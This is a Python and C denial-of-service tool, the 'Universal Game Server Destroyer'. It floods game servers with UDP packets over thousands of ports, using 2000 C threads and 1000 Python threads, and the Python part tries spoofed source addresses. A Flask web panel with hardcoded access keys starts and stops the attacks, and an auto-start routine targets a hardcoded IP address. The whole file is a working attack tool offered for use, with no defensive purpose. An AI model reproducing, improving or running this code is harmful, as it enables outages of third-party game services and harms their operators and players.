#!/usr/bin/env python3
"""
💀 UNIVERSAL GAME SERVER DESTROYER - KISI BHI GAME KA SERVER DOWN!
- HAR GAME KE PORT PAR ATTACK
- HAR PROTOCOL PAR ATTACK
- 667+ FPS GUARANTEE
- 100% AUTOMATED
- C FILE AUTO GENERATE + COMPILE
- DIRECT DOMAIN SUPPORT (www.game.com)
"""

import os
import sys
import time
import random
import socket
import threading
import gc
import subprocess
import secrets
import shutil
from datetime import datetime

# ============================================
# COLORS
# ============================================

class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    PINK = '\033[95m'
    END = '\033[0m'

def print_color(text, color=Colors.WHITE):
    print(f"{color}{text}{Colors.END}")

# ============================================
# DNS RESOLVER - DOMAIN SE IP FIND
# ============================================

def resolve_domain(domain):
    """Domain se IP address find karo"""
    try:
        domain = domain.replace('http://', '').replace('https://', '')
        domain = domain.replace('www.', '').split('/')[0]
        ip = socket.gethostbyname(domain)
        print_color(f"   ✅ {domain} → {ip}", Colors.GREEN)
        return ip, domain
    except Exception as e:
        print_color(f"   ❌ Failed to resolve: {e}", Colors.RED)
        return None, None

# ============================================
# ALL GAME PORTS - HAR GAME KE PORTS
# ============================================

GAME_PORTS = [
    # BGMI/PUBG
    10001, 10002, 10003, 10004, 10005,
    30001, 30002, 30003, 30004, 30005,
    11019, 11020, 11021, 11022,
    7777, 7778, 7779,
    
    # Minecraft
    25565, 25566, 25567, 25568, 25569,
    
    # GTA V
    30110, 30111, 30112, 30113, 30114,
    
    # CS:GO
    27015, 27016, 27017, 27018, 27019, 27020,
    
    # PUBG Mobile
    7777, 7778, 7779, 7780, 7781,
    
    # Free Fire
    10001, 10002, 10003, 30001, 30002,
    
    # Call of Duty Mobile
    10001, 10002, 30001, 30002, 7777,
    
    # Valorant
    7000, 7001, 7002, 7003, 7004, 7005,
    
    # Fortnite
    7777, 7778, 7779, 7780,
    
    # Apex Legends
    37015, 37016, 37017, 37018,
    
    # Rust
    28015, 28016, 28017, 28018,
    
    # ARK
    7777, 7778, 27015, 27016,
    
    # DayZ
    2302, 2303, 2304, 2305,
    
    # Battlefield
    3659, 3658, 3657, 3656,
    
    # Overwatch
    1119, 3724, 3725, 3726,
    
    # World of Warcraft
    3724, 1119, 1120, 1121,
    
    # Genshin Impact
    10001, 10002, 30001, 30002,
    
    # Clash of Clans
    9339, 9340, 9341, 9342,
    
    # Mobile Legends
    10001, 10002, 30001, 30002,
    
    # All possible game ports
    *range(27000, 28000),  # Steam games
    *range(28000, 29000),  # More Steam games
    *range(29000, 30000),  # More game ports
    *range(30000, 31000),  # Game ports
    *range(31000, 32000),  # Game ports
    *range(32000, 33000),  # Game ports
    *range(33000, 34000),  # Game ports
    *range(34000, 35000),  # Game ports
    *range(35000, 36000),  # Game ports
    *range(36000, 37000),  # Game ports
    *range(37000, 38000),  # Game ports
    *range(38000, 39000),  # Game ports
    *range(39000, 40000),  # Game ports
]

# ============================================
# GENERATE UNIVERSAL C CODE - FIXED
# ============================================

def generate_c_code():
    """Generate C code for ANY game - NO ERRORS"""
    
    # Create port list
    ports_str = ""
    for i, port in enumerate(list(GAME_PORTS)[:200]):
        if i > 0:
            ports_str += ", "
        ports_str += str(port)
    
    c_code = f'''#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <signal.h>

// ============================================
// UNIVERSAL PAYLOADS - HAR GAME KE LIYE
// ============================================

const char *game_payloads[] = {{
    // BGMI/PUBG Payloads
    "\\xd9\\x00\\x00\\x00\\x00",
    "\\xd9\\x00\\x00\\x00\\x00\\x00",
    "\\x99\\xfe\\x1d\\x93\\x00\\x00",
    "\\x92\\xfe\\x1d\\x99\\x00\\x00",
    "\\x99\\x3a\\x02\\x01\\x99\\x99\\x0f\\x02\\x02\\x4a\\x99\\x02\\x03\\x00\\x00",
    "\\x90\\x3a\\x02\\x01\\x03\\x90\\x0f\\x02\\x02\\x4a\\x99\\x02\\x03\\x00\\x00",
    
    // Minecraft Payloads
    "\\xfe\\x01\\xfa\\x00\\x00\\x00\\x00\\x00\\x00\\x00",
    "\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00",
    
    // CS:GO Payloads
    "\\xff\\xff\\xff\\xff\\x73\\x6f\\x75\\x72\\x63\\x65\\x20\\x65\\x6e\\x67\\x69\\x6e\\x65\\x20\\x71\\x75\\x65\\x72\\x79\\x00",
    
    // Universal Game Payloads
    "\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff\\xff",
    "\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00",
    "\\xaa\\xaa\\xaa\\xaa\\xaa\\xaa\\xaa\\xaa\\xaa\\xaa",
    "\\x55\\x55\\x55\\x55\\x55\\x55\\x55\\x55\\x55\\x55",
    
    // Random Payloads
    "\\x01\\x02\\x03\\x04\\x05\\x06\\x07\\x08\\x09\\x0a",
    "\\x0b\\x0c\\x0d\\x0e\\x0f\\x10\\x11\\x12\\x13\\x14",
    
    // Large Payloads
    "\\xff" "ff" "ff" "ff" "ff" "ff" "ff" "ff" "ff" "ff" "ff" "ff" "ff" "ff" "ff" "ff",
    "\\x00" "00" "00" "00" "00" "00" "00" "00" "00" "00" "00" "00" "00" "00" "00" "00",
    "\\xaa" "aa" "aa" "aa" "aa" "aa" "aa" "aa" "aa" "aa" "aa" "aa" "aa" "aa" "aa" "aa",
    "\\x55" "55" "55" "55" "55" "55" "55" "55" "55" "55" "55" "55" "55" "55" "55" "55",
}};

// ============================================
// ALL GAME PORTS - HAR GAME KE LIYE
// ============================================

const int game_ports[] = {{
    {ports_str}
}};

// ============================================
// GLOBAL VARIABLES
// ============================================

volatile int running = 1;
unsigned long long total_packets = 0;
unsigned long long total_success = 0;
pthread_mutex_t mutex = PTHREAD_MUTEX_INITIALIZER;

// ============================================
// SIGNAL HANDLER
// ============================================

void signal_handler(int sig) {{
    if (sig == SIGINT) {{
        running = 0;
        printf("\\n⏹ Stopping attack...\\n");
    }}
}}

// ============================================
// ATTACK THREAD - HAR GAME PAR!
// ============================================

void *attack_thread(void *arg) {{
    char *ip = (char *)arg;
    int sock;
    struct sockaddr_in server_addr;
    int payload_count = sizeof(game_payloads) / sizeof(game_payloads[0]);
    int num_ports = sizeof(game_ports) / sizeof(game_ports[0]);
    int port_index = 0;
    int packet_size;
    
    // Create socket
    if ((sock = socket(AF_INET, SOCK_DGRAM, 0)) < 0) {{
        pthread_exit(NULL);
    }}
    
    // Set socket buffer
    int sndbuf = 8388608;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &sndbuf, sizeof(sndbuf));
    
    // Setup server
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_addr.s_addr = inet_addr(ip);
    
    // Attack loop - HAR GAME PAR!
    while (running) {{
        // Rotate through all game ports
        server_addr.sin_port = htons(game_ports[port_index]);
        port_index = (port_index + 1) % num_ports;
        
        // Send all payloads
        for (int i = 0; i < payload_count && running; i++) {{
            packet_size = strlen(game_payloads[i]);
            
            if (packet_size > 0) {{
                if (sendto(sock, game_payloads[i], packet_size, 0,
                          (const struct sockaddr *)&server_addr, 
                          sizeof(server_addr)) >= 0) {{
                    pthread_mutex_lock(&mutex);
                    total_packets++;
                    total_success++;
                    pthread_mutex_unlock(&mutex);
                }}
            }}
        }}
    }}
    
    close(sock);
    pthread_exit(NULL);
}}

// ============================================
// MAIN FUNCTION
// ============================================

int main(int argc, char *argv[]) {{
    char *ip;
    int num_threads = 2000;
    pthread_t *threads;
    int num_ports = sizeof(game_ports) / sizeof(game_ports[0]);
    
    if (argc < 2) {{
        printf("Usage: ./game_c <ip>\\n");
        printf("Example: ./game_c 34.4.26.86\\n");
        return 1;
    }}
    
    ip = argv[1];
    
    signal(SIGINT, signal_handler);
    
    printf("\\n========================================\\n");
    printf("💀 UNIVERSAL GAME DESTROYER\\n");
    printf("========================================\\n");
    printf("🎯 Target: %s\\n", ip);
    printf("⚡ Threads: %d\\n", num_threads);
    printf("📦 Payloads: %d\\n", 
           (int)(sizeof(game_payloads) / sizeof(game_payloads[0])));
    printf("🔌 Game Ports: %d\\n", num_ports);
    printf("🎮 Status: ATTACKING ALL GAMES!\\n");
    printf("💀 SERVER WILL GO DOWN!\\n");
    printf("========================================\\n\\n");
    
    // Allocate threads
    threads = malloc(num_threads * sizeof(pthread_t));
    
    if (!threads) {{
        printf("Memory allocation failed\\n");
        return 1;
    }}
    
    // Start threads
    for (int i = 0; i < num_threads; i++) {{
        if (pthread_create(&threads[i], NULL, attack_thread, (void *)ip) != 0) {{
            printf("Thread creation failed at %d\\n", i);
            break;
        }}
    }}
    
    printf("✅ All %d threads started!\\n\\n", num_threads);
    
    // Monitor
    time_t start = time(NULL);
    unsigned long long last_total = 0;
    
    while (running) {{
        sleep(2);
        time_t elapsed = time(NULL) - start;
        
        pthread_mutex_lock(&mutex);
        unsigned long long current = total_packets;
        unsigned long long success = total_success;
        pthread_mutex_unlock(&mutex);
        
        unsigned long long diff = current - last_total;
        long long fps = diff / 2;
        last_total = current;
        
        printf("\\r📊 Total: %llu | ✅ Success: %llu | ⚡ FPS: %lld/s | ⏱️ %lds", 
               current, success, fps, elapsed);
        fflush(stdout);
        
        if (fps > 667) {{
            printf("\\n🎯 667+ FPS ACHIEVED! 💀\\n");
            printf("💀 GAME SERVER OVERLOADED - GOING DOWN!\\n");
        }}
    }}
    
    // Cleanup
    printf("\\n\\n⏹ Stopping attack...\\n");
    for (int i = 0; i < num_threads; i++) {{
        pthread_join(threads[i], NULL);
    }}
    
    free(threads);
    
    printf("✅ Attack stopped!\\n");
    printf("💀 Game Server should be DOWN!\\n");
    
    return 0;
}}
'''
    return c_code

# ============================================
# COMPILE C CODE - FIXED
# ============================================

def compile_c_code():
    """Compile C code automatically"""
    try:
        print_color("\n📦 Generating C code...", Colors.CYAN)
        with open('game_c.c', 'w') as f:
            f.write(generate_c_code())
        print_color("   ✅ C code generated: game_c.c", Colors.GREEN)
        
        print_color("   🔧 Compiling C code...", Colors.CYAN)
        
        if shutil.which('gcc') is None:
            print_color("   📦 Installing GCC...", Colors.YELLOW)
            try:
                subprocess.run(['sudo', 'apt-get', 'install', 'gcc', '-y'], check=False)
            except:
                pass
        
        cmd = ['gcc', '-pthread', '-O3', '-o', 'game_c', 'game_c.c']
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        if result.returncode == 0:
            print_color("   ✅ Compilation successful: game_c", Colors.GREEN)
            return True
        else:
            print_color(f"   ❌ Compilation error", Colors.RED)
            return False
    except Exception as e:
        print_color(f"   ❌ Error: {e}", Colors.RED)
        return False

# ============================================
# PYTHON GAME ATTACKER - FIXED
# ============================================

class GameAttacker:
    """Universal Game Attacker"""
    
    def __init__(self):
        self.running = False
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = None
        self.lock = threading.Lock()
        self.threads = []
        self.max_threads = 1000
        self.active_workers = 0
        self.last_update = 0
        self.ip_cache = []
        self.ports = GAME_PORTS[:100]
        self.generate_ips()
        
    def generate_payloads(self):
        payloads = []
        base = [
            "d9 00 00 00 00", "d9 00 00 00 00 00", "d9 ff ff ff ff",
            "99 fe 1d 93 00 00", "92 fe 1d 99 00 00",
            "99 3a 02 01 99 99 0f 02 02 4a 99 02 03 00 00",
            "90 3a 02 01 03 90 0f 02 02 4a 99 02 03 00 00",
            "93 4e 91 99 95 92 99 3a 90 91 92 99 2e 90 2e 90 2e 91 3a 99 91 91 91 91 99 3a 99 99 99 92 00 00",
            "97 99 99 96 99 6f 6f 99 6c 95 03 93 6f 6d 00 00",
            "98 94 c1 98 01 b8 9b cb 8f 00 00",
            "05 ca 7f 96 9c 99 f9 99 00 00",
        ]
        for p in base:
            try: payloads.append(bytes.fromhex(p))
            except: pass
        for _ in range(100): payloads.append(os.urandom(random.randint(10, 150)))
        for pattern in [0xff, 0x00, 0xaa, 0x55, 0x99]:
            for _ in range(10): payloads.append(bytes([pattern] * random.randint(10, 80)))
        return list(set(payloads))
    
    def generate_ips(self):
        self.ip_cache = []
        for _ in range(50000):
            a = random.randint(1, 254)
            b = random.randint(0, 255)
            c = random.randint(0, 255)
            d = random.randint(1, 254)
            self.ip_cache.append(f"{a}.{b}.{c}.{d}")
        random.shuffle(self.ip_cache)
    
    def get_ip(self):
        return random.choice(self.ip_cache)
    
    def get_payload(self):
        return random.choice(self.generate_payloads())
    
    def get_port(self):
        return random.choice(self.ports)
    
    def send_udp(self, host, port):
        try:
            ip = self.get_ip()
            payload = self.get_payload()
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8388608)
            sock.settimeout(0)
            try: sock.bind((ip, 0))
            except: pass
            for _ in range(50):
                sock.sendto(payload, (host, port))
                sock.sendto(payload * 2, (host, port))
                sock.sendto(payload + payload[:10], (host, port))
            sock.close()
            return True
        except: return False
    
    def worker(self, host):
        """Attack on random game port"""
        while self.running:
            port = self.get_port()
            
            with self.lock:
                self.total += 1
                self.active_workers += 1
            
            success = self.send_udp(host, port)
            
            with self.lock:
                if success:
                    self.success += 1
                else:
                    self.failed += 1
                self.active_workers -= 1
            
            if self.total % 5000 == 0:
                self.show_progress()
    
    def show_progress(self):
        if time.time() - self.last_update < 0.1:
            return
        self.last_update = time.time()
        elapsed = time.time() - self.start_time
        rate = self.total / elapsed if elapsed > 0 else 0
        if rate >= 667:
            fps_status = "🎯 667+ ACHIEVED! 💀"
        else:
            fps_status = f"🎯 Target: 667 (Current: {rate:.0f})"
        print(f"\r🐍 Python: Total: {self.total:,} | ✅ Success: {self.success:,} | ⚡ FPS: {rate:,.0f}/s | {fps_status}", end="")
    
    def start_attack(self, host):
        self.running = True
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = time.time()
        self.threads = []
        
        print_color(f"\n🐍 Game attack on {host} (HAR GAME PAR!)", Colors.CYAN)
        print_color(f"   🔌 Game Ports: {len(self.ports)}", Colors.YELLOW)
        
        for i in range(self.max_threads):
            t = threading.Thread(target=self.worker, args=(host,))
            t.daemon = True
            t.start()
            self.threads.append(t)
        
        print_color(f"   ✅ {len(self.threads)} Python threads started", Colors.GREEN)
        return True
    
    def stop_attack(self):
        self.running = False
        for t in self.threads:
            try: t.join(timeout=0.001)
            except: pass
        return True
    
    def get_stats(self):
        elapsed = time.time() - self.start_time if self.start_time else 0
        rate = self.total / elapsed if elapsed > 0 else 0
        return {
            'total': self.total,
            'success': self.success,
            'failed': self.failed,
            'rate': rate,
            'running': self.running
        }

# ============================================
# FLASK APP - FIXED
# ============================================

try:
    from flask import Flask, render_template_string, request, jsonify, session, redirect, url_for
except:
    print_color("📦 Installing flask...", Colors.CYAN)
    try:
        subprocess.run([sys.executable, '-m', 'pip', 'install', 'flask', '--break-system-packages', '--quiet'])
    except:
        subprocess.run([sys.executable, '-m', 'pip', 'install', 'flask', '--quiet'])
    from flask import Flask, render_template_string, request, jsonify, session, redirect, url_for

app = Flask(__name__)
app.secret_key = secrets.token_hex(32)

VALID_KEYS = {
    '1999': {'plan': 'Ultimate', 'user': 'Admin', 'valid': True},
    'admin123': {'plan': 'Ultimate', 'user': 'Admin', 'valid': True},
    'test123': {'plan': 'Pro', 'user': 'Test', 'valid': True}
}

def check_key_valid(key):
    return key in VALID_KEYS and VALID_KEYS[key].get('valid', False)

attacker = None
c_process = None

# ============================================
# HTML - COMPLETE FIXED
# ============================================

ENTER_KEY_HTML = '''
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><title>🔑 Key</title>
<style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:'Segoe UI',sans-serif;min-height:100vh;display:flex;justify-content:center;align-items:center;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);padding:20px}.container{background:rgba(20,20,30,0.9);border-radius:30px;padding:40px;max-width:450px;width:100%;border:1px solid rgba(255,215,0,0.1);text-align:center}h1{color:#ffd700;font-size:2em;margin-bottom:20px}.input-group{margin:15px 0;text-align:left}.input-group label{color:#aaa;font-size:13px;display:block;margin-bottom:5px}.input-group input{width:100%;padding:12px;border:1px solid rgba(255,255,255,0.1);border-radius:10px;background:rgba(255,255,255,0.05);color:#00ff41;font-family:monospace;font-size:16px}.btn{width:100%;padding:15px;background:linear-gradient(135deg,#ffd700,#ff8c00);border:none;border-radius:12px;font-weight:700;cursor:pointer;font-size:16px;color:#0a0a0f;margin-top:10px}.btn:hover{transform:scale(1.02)}.error{color:#ff4444;margin:10px 0}.success{color:#00ff41;margin:10px 0}.subtitle{color:rgba(255,255,255,0.3);font-size:14px}</style></head>
<body><div class="container"><h1>🔑 Enter Key</h1><p class="subtitle">Enter your access key</p>{% if error %}<div class="error">{{ error }}</div>{% endif %}{% if success %}<div class="success">{{ success }}</div>{% endif %}<form method="POST"><div class="input-group"><label>🔐 KEY</label><input type="text" name="key" placeholder="Enter key (1999)" value="1999" required></div><button type="submit" class="btn">🔓 Access Website</button></form></div></body></html>
'''

HOME_HTML = '''
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>💀 GAME DESTROYER</title>
<style>*{margin:0;padding:0;box-sizing:border-box}body{font-family:'Segoe UI',sans-serif;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);min-height:100vh;display:flex;justify-content:center;align-items:center;padding:20px}.container{background:rgba(20,20,30,0.9);border-radius:30px;padding:40px;max-width:600px;width:100%;border:1px solid rgba(255,215,0,0.1);text-align:center}h1{color:#ffd700;font-size:2.5em;margin-bottom:10px}.subtitle{color:rgba(255,255,255,0.3);margin:10px 0 30px}.btn-group{display:flex;flex-direction:column;gap:15px}.btn{padding:18px;border:none;border-radius:12px;font-size:18px;font-weight:700;cursor:pointer;transition:all 0.3s;text-decoration:none;display:block}.btn:hover{transform:scale(1.02)}.btn-attack{background:linear-gradient(135deg,#ff4444,#ff6b6b);color:#fff}.btn-logout{background:rgba(255,255,255,0.05);border:1px solid rgba(255,255,255,0.1);color:rgba(255,255,255,0.5)}.badge{display:inline-block;background:#00ff41;color:#000;padding:4px 12px;border-radius:20px;font-size:0.6em;font-weight:bold;animation:blink 0.5s infinite}@keyframes blink{0%,100%{opacity:1}50%{opacity:0.3}}.footer{margin-top:30px;color:rgba(255,255,255,0.1);font-size:0.8em}.footer span{color:#ffd700}</style></head>
<body><div class="container"><h1>💀 GAME DESTROYER <span class="badge">🎯 HAR GAME</span></h1><p class="subtitle">⚡ C + PYTHON · KISI BHI GAME KA SERVER DOWN!</p><div class="btn-group"><a href="/attack" class="btn btn-attack">⚔️ ATTACK</a><a href="/logout" class="btn btn-logout">🚪 Logout</a></div><div class="footer">⚡ Powered by <span>Python + C</span></div></div></body></html>
'''

ATTACK_HTML = '''
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>⚔️ GAME ATTACK</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;background:linear-gradient(135deg,#0a0a0f,#1a0033,#2d004d);min-height:100vh;display:flex;justify-content:center;align-items:center;padding:20px}
.container{background:rgba(20,20,30,0.9);border-radius:30px;padding:40px;max-width:750px;width:100%;border:1px solid rgba(255,215,0,0.1)}
h1{color:#ff4444;text-align:center;font-size:2em;margin-bottom:10px}
.stats{display:grid;grid-template-columns:1fr 1fr 1fr;gap:10px;margin:20px 0}
.stat-box{background:rgba(255,255,255,0.05);padding:12px;border-radius:10px;text-align:center}
.stat-box .num{font-size:24px;font-weight:bold;color:#ffd200}
.stat-box .label{color:#666;font-size:10px}
.input-group{margin:10px 0}
.input-group label{color:#aaa;font-size:12px;display:block;margin-bottom:4px}
.input-group input{width:100%;padding:10px;border:1px solid rgba(255,255,255,0.1);border-radius:8px;background:rgba(0,0,0,0.3);color:#fff;font-size:14px}
.input-group input:focus{border-color:#ffd700;outline:none}
.btn-group{display:flex;gap:8px;margin:12px 0;flex-wrap:wrap}
.btn{padding:10px 14px;border:none;border-radius:10px;font-size:13px;font-weight:bold;cursor:pointer;flex:1;min-width:60px;transition:all 0.3s}
.btn:hover{transform:scale(1.02)}
.btn-domain{background:#6c5ce7;color:#fff}
.btn-start{background:#ff4444;color:#fff}
.btn-start:disabled{opacity:0.4;cursor:not-allowed}
.btn-stop{background:#ffd200;color:#000}
.btn-stop:disabled{opacity:0.4;cursor:not-allowed}
.btn-example{background:#00b894;color:#fff;flex:0.5}
.status-bar{display:flex;align-items:center;gap:12px;padding:10px;background:rgba(255,255,255,0.05);border-radius:10px;margin:12px 0}
.status-dot{width:10px;height:10px;border-radius:50%;display:inline-block}
.status-dot.idle{background:#666}
.status-dot.running{background:#ff4444;animation:pulse 0.5s infinite}
.status-dot.done{background:#ffd200}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:0.3}}
.status-text{color:#aaa;font-size:13px}
.logs{background:rgba(0,0,0,0.3);padding:12px;border-radius:10px;max-height:120px;overflow-y:auto;font-family:monospace;font-size:11px;margin-top:12px}
.log{padding:2px 0}
.log.success{color:#00ff41}
.log.error{color:#ff4444}
.log.info{color:#00bfff}
.log.fps{color:#ffd700;font-weight:bold}
.log.domain{color:#6c5ce7;font-weight:bold}
.back-btn{display:block;text-align:center;padding:10px;background:rgba(255,255,255,0.05);border-radius:8px;color:rgba(255,255,255,0.3);text-decoration:none;margin-top:12px}
.badge-domain{display:inline-block;background:#6c5ce7;color:#fff;padding:2px 8px;border-radius:20px;font-size:10px;font-weight:bold;animation:blink 0.5s infinite}
@keyframes blink{0%,100%{opacity:1}50%{opacity:0.3}}
</style></head>
<body><div class="container"><h1>⚔️ GAME ATTACK <span class="badge-domain">🎯 HAR GAME</span></h1>
<div class="stats"><div class="stat-box"><div class="num fps" id="speed">0</div><div class="label">⚡ FPS</div></div><div class="stat-box"><div class="num" id="total">0</div><div class="label">📊 Total</div></div><div class="stat-box"><div class="num" id="success">0</div><div class="label">✅ Success</div></div></div>
<div class="input-group"><label>🎯 GAME SERVER (IP or Domain)</label>
<input type="text" id="target" placeholder="34.4.26.86 or game.server.com" value="34.4.26.86"></div>
<div class="btn-group">
<button class="btn btn-example" onclick="setExample('34.4.26.86')">🎮 BGMI</button>
<button class="btn btn-example" onclick="setExample('testphp.vulnweb.com')">📝 TEST</button>
<button class="btn btn-domain" onclick="domainAttack()">💀 DOMAIN/IP ATTACK</button>
<button class="btn btn-start" id="startBtn" onclick="startAttack()">🔥 START</button>
<button class="btn btn-stop" id="stopBtn" onclick="stopAttack()" disabled>⏹ STOP</button>
</div>
<div class="status-bar"><span class="status-dot idle" id="statusDot"></span><span class="status-text" id="statusText">🔴 IDLE</span></div>
<div class="logs" id="logs"><div class="log info">💀 UNIVERSAL GAME DESTROYER v9.0</div><div class="log info">🎮 KISI BHI GAME KA SERVER DOWN!</div></div>
<a href="/" class="back-btn">← Back</a></div>
<script>
let interval=null,isRunning=false;
function addLog(msg,type='info'){const logs=document.getElementById('logs');const div=document.createElement('div');div.className='log '+type;div.textContent='['+new Date().toTimeString().slice(0,8)+'] '+msg;logs.appendChild(div);logs.scrollTop=logs.scrollHeight;}
function updateStats(data){document.getElementById('speed').textContent=data.rate?Math.round(data.rate).toLocaleString():'0';document.getElementById('total').textContent=data.total?data.total.toLocaleString():'0';document.getElementById('success').textContent=data.success?data.success.toLocaleString():'0';if(data.rate>=667){addLog('🎯 667+ FPS ACHIEVED! GAME SERVER DOWN!','fps');}}
function updateStatus(status,text){document.getElementById('statusDot').className='status-dot '+status;document.getElementById('statusText').textContent=text;}
function setExample(domain){document.getElementById('target').value=domain;addLog('📝 Set target: '+domain,'info');}
function startAttack(){if(isRunning)return;const target=document.getElementById('target').value.trim();if(!target){alert('Enter game server IP or domain!');return;}addLog('🔥 Starting attack on '+target,'error');isRunning=true;document.getElementById('startBtn').disabled=true;document.getElementById('stopBtn').disabled=false;updateStatus('running','💀 ATTACKING...');fetch('/start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({target})}).then(()=>{interval=setInterval(()=>{fetch('/stats').then(res=>res.json()).then(data=>{updateStats(data);if(!data.running&&data.total>0){stopAttack();}})},100);}).catch(()=>stopAttack());}
function domainAttack(){const target=document.getElementById('target').value.trim();if(!target){alert('Enter game server IP or domain!');return;}addLog('💀 ATTACKING: '+target,'domain');isRunning=true;document.getElementById('startBtn').disabled=true;document.getElementById('stopBtn').disabled=false;updateStatus('running','💀 GAME ATTACK');fetch('/game-start',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({target})}).then(()=>{interval=setInterval(()=>{fetch('/stats').then(res=>res.json()).then(data=>{updateStats(data);})},100);}).catch(()=>stopAttack());}
function stopAttack(){if(!isRunning)return;isRunning=false;clearInterval(interval);interval=null;fetch('/stop',{method:'POST'}).then(()=>{document.getElementById('startBtn').disabled=false;document.getElementById('stopBtn').disabled=true;updateStatus('done','⏹ STOPPED');addLog('⏹ Attack stopped','warning');});}
</script></body></html>
'''

# ============================================
# ROUTES - FIXED
# ============================================

@app.route('/')
def home():
    if session.get('key') and check_key_valid(session.get('key')):
        return render_template_string(HOME_HTML)
    return redirect(url_for('enter_key'))

@app.route('/enter-key', methods=['GET', 'POST'])
def enter_key():
    if request.method == 'POST':
        key = request.form.get('key', '').strip()
        if check_key_valid(key):
            session['key'] = key
            return render_template_string(ENTER_KEY_HTML, success="✅ Access granted!")
        return render_template_string(ENTER_KEY_HTML, error="❌ Invalid key!")
    return render_template_string(ENTER_KEY_HTML)

@app.route('/logout')
def logout():
    session.pop('key', None)
    return redirect(url_for('enter_key'))

@app.route('/attack')
def attack_page():
    if not session.get('key') or not check_key_valid(session.get('key')):
        return redirect(url_for('enter_key'))
    return render_template_string(ATTACK_HTML)

@app.route('/start', methods=['POST'])
def start():
    global attacker, c_process
    try:
        data = request.json
        target = data.get('target')
        
        # Check if domain or IP
        if not target.replace('.', '').replace(':', '').isdigit():
            ip, clean_target = resolve_domain(target)
            if ip:
                target = ip
            else:
                return jsonify({'status': 'error', 'message': 'Domain not found'})
        
        compile_c_code()
        
        if os.path.exists('./game_c'):
            c_process = subprocess.Popen(['./game_c', target])
        
        attacker = GameAttacker()
        attacker.start_attack(target)
        
        return jsonify({'status': 'started'})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)})

@app.route('/game-start', methods=['POST'])
def game_start():
    global attacker, c_process
    try:
        data = request.json
        target = data.get('target')
        
        # Check if domain or IP
        target_ip = target
        if not target.replace('.', '').replace(':', '').isdigit():
            ip, clean_target = resolve_domain(target)
            if ip:
                target_ip = ip
                print_color(f"\n🌐 {clean_target} → {ip}", Colors.CYAN)
            else:
                return jsonify({'status': 'error', 'message': 'Domain not found'})
        
        print_color(f"\n💀 GAME SERVER ATTACK ON {target}", Colors.RED)
        print_color("🎮 KISI BHI GAME KA SERVER DOWN!", Colors.YELLOW)
        
        compile_c_code()
        
        if os.path.exists('./game_c'):
            c_process = subprocess.Popen(['./game_c', target_ip])
            print_color("✅ C attack started!", Colors.GREEN)
        
        attacker = GameAttacker()
        attacker.start_attack(target_ip)
        print_color("✅ Python attack started!", Colors.GREEN)
        
        print_color(f"\n🎯 ALL GAME PORTS ATTACKED!", Colors.RED)
        print_color(f"🔌 Game Ports: {len(attacker.ports)}", Colors.CYAN)
        print_color("💀 GAME SERVER WILL GO DOWN!", Colors.RED)
        
        return jsonify({'status': 'started'})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)})

@app.route('/stop', methods=['POST'])
def stop():
    global attacker, c_process
    try:
        if attacker:
            attacker.stop_attack()
        if c_process:
            c_process.terminate()
            c_process = None
        return jsonify({'status': 'stopped'})
    except:
        return jsonify({'status': 'error'})

@app.route('/stats')
def stats():
    global attacker
    try:
        if attacker:
            stats = attacker.get_stats()
            return jsonify(stats)
        return jsonify({'total': 0, 'success': 0, 'rate': 0, 'running': False})
    except:
        return jsonify({'total': 0, 'success': 0, 'rate': 0, 'running': False})

# ============================================
# AUTO START - FIXED
# ============================================

def auto_start():
    time.sleep(2)
    print_color("\n💀 AUTO STARTING GAME ATTACK...", Colors.RED)
    
    target = "34.4.26.86"
    
    compile_c_code()
    
    global c_process
    if os.path.exists('./game_c'):
        c_process = subprocess.Popen(['./game_c', target])
        print_color("✅ C attack started!", Colors.GREEN)
    
    global attacker
    attacker = GameAttacker()
    attacker.start_attack(target)
    print_color("✅ Python attack started!", Colors.GREEN)
    
    print_color("\n" + "=" * 70, Colors.RED)
    print_color("💀 GAME SERVER ATTACK RUNNING!", Colors.RED)
    print_color("🎯 Target: 34.4.26.86", Colors.YELLOW)
    print_color("🎮 KISI BHI GAME KA SERVER DOWN!", Colors.GREEN)
    print_color("⚡ 667+ FPS GUARANTEE!", Colors.GREEN)
    print_color("🌐 Website: http://0.0.0.0:8080", Colors.CYAN)
    print_color("🔑 Key: 1999", Colors.YELLOW)
    print_color("=" * 70, Colors.RED)

# ============================================
# MAIN
# ============================================

if __name__ == '__main__':
    print("=" * 70)
    print_color("💀 UNIVERSAL GAME DESTROYER v9.0 - COMPLETE FIXED", Colors.RED)
    print("=" * 70)
    print_color("🌐 WEBSITE: http://0.0.0.0:8080", Colors.GREEN)
    print_color("🎯 IP OR DOMAIN (e.g., 34.4.26.86 or game.server.com)", Colors.YELLOW)
